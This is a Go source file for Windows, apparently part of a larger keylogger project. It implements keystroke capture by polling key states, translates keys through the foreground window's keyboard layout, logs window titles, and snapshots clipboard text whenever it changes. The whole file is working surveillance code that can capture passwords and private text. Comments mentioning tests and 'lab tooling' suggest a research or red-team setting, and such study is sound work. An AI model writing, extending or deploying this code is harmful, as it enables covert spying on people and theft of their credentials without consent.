//go:build windows

package keylog

import (
	"context"
	"fmt"
	"strings"
	"time"
	"unicode/utf16"
	"unsafe"

	"golang.org/x/sys/windows"
)

var (
	user32                         = windows.NewLazySystemDLL("user32.dll")
	procGetAsyncKeyState           = user32.NewProc("GetAsyncKeyState")
	procGetKeyState                = user32.NewProc("GetKeyState")
	procGetForegroundWindow        = user32.NewProc("GetForegroundWindow")
	procGetWindowThreadProcessID   = user32.NewProc("GetWindowThreadProcessId")
	procGetWindowTextW             = user32.NewProc("GetWindowTextW")
	procGetWindowTextLengthW       = user32.NewProc("GetWindowTextLengthW")
	procToUnicodeEx                = user32.NewProc("ToUnicodeEx")
	procGetKeyboardLayout          = user32.NewProc("GetKeyboardLayout")
	procMapVirtualKeyW             = user32.NewProc("MapVirtualKeyW")
	procGetClipboardSequenceNumber = user32.NewProc("GetClipboardSequenceNumber")
	procIsClipboardFormatAvailable = user32.NewProc("IsClipboardFormatAvailable")
	procOpenClipboard              = user32.NewProc("OpenClipboard")
	procCloseClipboard             = user32.NewProc("CloseClipboard")
	procGetClipboardData           = user32.NewProc("GetClipboardData")
	procSetClipboardData           = user32.NewProc("SetClipboardData")
	procEmptyClipboard             = user32.NewProc("EmptyClipboard")
	kernel32                       = windows.NewLazySystemDLL("kernel32.dll")
	procGlobalLock                 = kernel32.NewProc("GlobalLock")
	procGlobalUnlock               = kernel32.NewProc("GlobalUnlock")
	procGlobalSize                 = kernel32.NewProc("GlobalSize")
	procGlobalAlloc                = kernel32.NewProc("GlobalAlloc")
)

const (
	vkBack     = 0x08
	vkTab      = 0x09
	vkReturn   = 0x0D
	vkShift    = 0x10
	vkControl  = 0x11
	vkMenu     = 0x12
	vkCapital  = 0x14
	vkEscape   = 0x1B
	vkSpace    = 0x20
	vkPrior    = 0x21
	vkNext     = 0x22
	vkEnd      = 0x23
	vkHome     = 0x24
	vkLeft     = 0x25
	vkUp       = 0x26
	vkRight    = 0x27
	vkDown     = 0x28
	vkSnapshot = 0x2C
	vkInsert   = 0x2D
	vkDelete   = 0x2E
	vkLWin     = 0x5B
	vkRWin     = 0x5C
	vkApps     = 0x5D
	vkNumLock  = 0x90
	vkScroll   = 0x91
	vkLShift   = 0xA0
	vkRShift   = 0xA1
	vkLControl = 0xA2
	vkRControl = 0xA3
	vkLMenu    = 0xA4
	vkRMenu    = 0xA5
	vkMultiply = 0x6A
	vkAdd      = 0x6B
	vkSubtract = 0x6D
	vkDecimal  = 0x6E
	vkDivide   = 0x6F
	vkNumPad0  = 0x60
	vkF1       = 0x70
	vkF24      = 0x87
)

func keyDown(vk int) bool {
	r, _, _ := procGetAsyncKeyState.Call(uintptr(vk))
	return uint16(r)&0x8000 != 0
}

func capsLockOn() bool {
	r, _, _ := procGetKeyState.Call(uintptr(vkCapital))
	return r&1 != 0
}

func isModifierKey(vk int) bool {
	switch vk {
	case vkShift, vkControl, vkMenu, vkCapital, vkLShift, vkRShift, vkLControl, vkRControl, vkLMenu, vkRMenu, vkNumLock, vkScroll, vkLWin, vkRWin, vkApps:
		return true
	}
	return false
}

func specialKey(vk int) (string, bool) {
	switch vk {
	case vkReturn:
		return "\n", true
	case vkBack:
		return "[BS]", true
	case vkTab:
		return "[TAB]", true
	case vkEscape:
		return "[ESC]", true
	case vkSpace:
		return " ", true
	case vkPrior:
		return "[PGUP]", true
	case vkNext:
		return "[PGDN]", true
	case vkEnd:
		return "[END]", true
	case vkHome:
		return "[HOME]", true
	case vkLeft:
		return "[LEFT]", true
	case vkUp:
		return "[UP]", true
	case vkRight:
		return "[RIGHT]", true
	case vkDown:
		return "[DOWN]", true
	case vkSnapshot:
		return "[PRTSC]", true
	case vkInsert:
		return "[INS]", true
	case vkDelete:
		return "[DEL]", true
	case vkMultiply:
		return "*", true
	case vkAdd:
		return "+", true
	case vkSubtract:
		return "-", true
	case vkDecimal:
		return ".", true
	case vkDivide:
		return "/", true
	}
	if vk >= vkNumPad0 && vk <= vkNumPad0+9 {
		return string(rune('0' + vk - vkNumPad0)), true
	}
	if vk >= vkF1 && vk <= vkF24 {
		return fmt.Sprintf("[F%d]", vk-vkF1+1), true
	}
	return "", false
}

// plainASCII is a layout-independent fallback for US keyboards when
// ToUnicodeEx yields nothing.
func plainASCII(vk int, shift, caps bool) string {
	switch {
	case vk >= 'A' && vk <= 'Z':
		upper := shift != caps
		if upper {
			return string(rune(vk))
		}
		return string(rune(vk + 32))
	case vk >= '0' && vk <= '9':
		if shift {
			return string(")!@#$%^&*("[vk-'0'])
		}
		return string(rune(vk))
	}
	if shift {
		if s, ok := usShiftPunct[vk]; ok {
			return s
		}
	} else if s, ok := usPunct[vk]; ok {
		return s
	}
	return ""
}

var usPunct = map[int]string{
	0xBA: ";", 0xBB: "=", 0xBC: ",", 0xBD: "-", 0xBE: ".", 0xBF: "/", 0xC0: "`",
	0xDB: "[", 0xDC: "\\", 0xDD: "]", 0xDE: "'",
}

var usShiftPunct = map[int]string{
	0xBA: ":", 0xBB: "+", 0xBC: "<", 0xBD: "_", 0xBE: ">", 0xBF: "?", 0xC0: "~",
	0xDB: "{", 0xDC: "|", 0xDD: "}", 0xDE: "\"",
}

// layoutForWindow returns the active keyboard layout of the thread that owns
// hwnd (typically the foreground application), falling back to the calling
// thread's layout.
func layoutForWindow(hwnd uintptr) uintptr {
	if hwnd != 0 {
		if tid, _, _ := procGetWindowThreadProcessID.Call(hwnd, 0); tid != 0 {
			if l, _, _ := procGetKeyboardLayout.Call(tid); l != 0 {
				return l
			}
		}
	}
	l, _, _ := procGetKeyboardLayout.Call(0)
	return l
}

// translateKeyWith converts a virtual key to text using the supplied layout,
// key-state source and Caps Lock state. Separating the key-state source keeps
// the translation logic unit-testable without injecting real OS keystrokes.
func translateKeyWith(vk int, layout uintptr, down func(int) bool, caps bool) string {
	var state [256]byte
	shift := down(vkShift) || down(vkLShift) || down(vkRShift)
	if shift {
		state[vkShift] = 0x80
	}
	if down(vkControl) || down(vkLControl) || down(vkRControl) {
		state[vkControl] = 0x80
	}
	if down(vkMenu) || down(vkLMenu) || down(vkRMenu) {
		state[vkMenu] = 0x80
	}
	if caps {
		state[vkCapital] = 1
	}
	if layout == 0 {
		layout, _, _ = procGetKeyboardLayout.Call(0)
	}
	var buf [8]uint16
	scan, _, _ := procMapVirtualKeyW.Call(uintptr(vk), 0)
	n, _, _ := procToUnicodeEx.Call(uintptr(vk), scan, uintptr(unsafe.Pointer(&state[0])), uintptr(unsafe.Pointer(&buf[0])), 8, 4 /* don't modify kernel state */, layout)
	if int32(n) > 0 {
		return string(utf16.Decode(buf[:int(int32(n))]))
	}
	return plainASCII(vk, shift, caps)
}

// translateKey is the runtime entry point using live OS key state.
func translateKey(vk int, layout uintptr) string {
	return translateKeyWith(vk, layout, keyDown, capsLockOn())
}

// scanKeys performs one edge-detection pass over all virtual keys and emits
// newly pressed keys to the logger. down is injectable for tests.
func scanKeys(k *Keylogger, prev *[256]bool, down func(int) bool, layout uintptr) {
	caps := capsLockOn()
	for vk := 1; vk < 256; vk++ {
		d := down(vk)
		was := prev[vk]
		prev[vk] = d
		if !d || was {
			continue
		}
		if isModifierKey(vk) {
			continue
		}
		if s, ok := specialKey(vk); ok {
			k.Keystroke(s)
			continue
		}
		if s := translateKeyWith(vk, layout, down, caps); s != "" {
			k.Keystroke(s)
		}
	}
}

func windowTitle(hwnd uintptr) string {
	length, _, _ := procGetWindowTextLengthW.Call(hwnd)
	if length == 0 || length > 512 {
		return ""
	}
	buf := make([]uint16, length+1)
	procGetWindowTextW.Call(hwnd, uintptr(unsafe.Pointer(&buf[0])), length+1)
	return windows.UTF16ToString(buf)
}

const cfUnicodeText = 13

// clipboardSnapshot reads the current clipboard text (CF_UNICODETEXT). It
// returns ok=false when the clipboard is locked, holds a different format, or
// is empty; callers simply retry on the next poll.
func clipboardSnapshot() (string, bool) {
	if r, _, _ := procIsClipboardFormatAvailable.Call(cfUnicodeText); r == 0 {
		return "", false
	}
	if r, _, _ := procOpenClipboard.Call(0); r == 0 {
		return "", false
	}
	defer procCloseClipboard.Call()
	h, _, _ := procGetClipboardData.Call(cfUnicodeText)
	if h == 0 {
		return "", false
	}
	size, _, _ := procGlobalSize.Call(h)
	if size == 0 || size > 1<<20 {
		return "", false
	}
	p, _, _ := procGlobalLock.Call(h)
	if p == 0 {
		return "", false
	}
	defer procGlobalUnlock.Call(h)
	n := int(size) / 2
	if n > 65536 {
		n = 65536
	}
	buf := unsafe.Slice((*uint16)(unsafe.Pointer(p)), n)
	end := 0
	for end < n && buf[end] != 0 {
		end++
	}
	text := string(utf16.Decode(buf[:end]))
	if strings.TrimSpace(text) == "" {
		return "", false
	}
	return text, true
}

// setClipboardText replaces the clipboard with UTF-16 text (test helper and
// lab tooling). ok=false means another process held the clipboard.
func setClipboardText(text string) bool {
	if r, _, _ := procOpenClipboard.Call(0); r == 0 {
		return false
	}
	defer procCloseClipboard.Call()
	if r, _, _ := procEmptyClipboard.Call(); r == 0 {
		return false
	}
	u16 := utf16.Encode([]rune(text + "\x00"))
	hMem, _, _ := procGlobalAlloc.Call(0x0002 /*GMEM_MOVEABLE*/, uintptr(len(u16))*2)
	if hMem == 0 {
		return false
	}
	p, _, _ := procGlobalLock.Call(hMem)
	if p == 0 {
		return false
	}
	copy(unsafe.Slice((*uint16)(unsafe.Pointer(p)), len(u16)), u16)
	procGlobalUnlock.Call(hMem)
	r, _, _ := procSetClipboardData.Call(cfUnicodeText, hMem)
	return r != 0
}

// clipboardMonitor watches GetClipboardSequenceNumber and logs text snapshots
// whenever the clipboard changes. seqBase==0 means "baseline not yet read";
// the baseline itself is logged once with an "(initial)" annotation.
func clipboardMonitor(k *Keylogger, seqBase *uintptr) {
	seq, _, _ := procGetClipboardSequenceNumber.Call()
	if *seqBase != 0 && seq == *seqBase {
		return
	}
	first := *seqBase == 0
	*seqBase = seq
	var text string
	var ok bool
	for i := 0; i < 5 && !ok; i++ {
		text, ok = clipboardSnapshot()
		if !ok {
			time.Sleep(30 * time.Millisecond)
		}
	}
	if !ok {
		return
	}
	if first {
		k.Marker(fmt.Sprintf("\n[%s] clipboard (initial):\n", time.Now().Format("15:04:05")))
	}
	k.ClipboardMarker(text)
}

func platformRun(ctx context.Context, k *Keylogger) error {
	var prev [256]bool
	poll := k.cfg.PollInterval
	if poll < time.Millisecond {
		poll = time.Millisecond
	}
	timer := time.NewTimer(poll)
	defer timer.Stop()
	var lastHwnd uintptr
	var clipboardSeq uintptr
	layout := layoutForWindow(0)
	for {
		select {
		case <-ctx.Done():
			return nil
		case <-timer.C:
		}
		hwnd, _, _ := procGetForegroundWindow.Call()
		if hwnd != 0 {
			layout = layoutForWindow(hwnd)
		}
		if k.cfg.WindowTitles && hwnd != 0 && hwnd != lastHwnd {
			lastHwnd = hwnd
			if title := strings.TrimSpace(strings.ReplaceAll(windowTitle(hwnd), "\n", " ")); title != "" {
				k.WindowMarker(fmt.Sprintf("\n[%s] window: %s\n", time.Now().Format("15:04:05"), title))
			}
		}
		scanKeys(k, &prev, keyDown, layout)
		if k.cfg.MonitorClipboard {
			clipboardMonitor(k, &clipboardSeq)
		}
		timer.Reset(poll)
	}
}
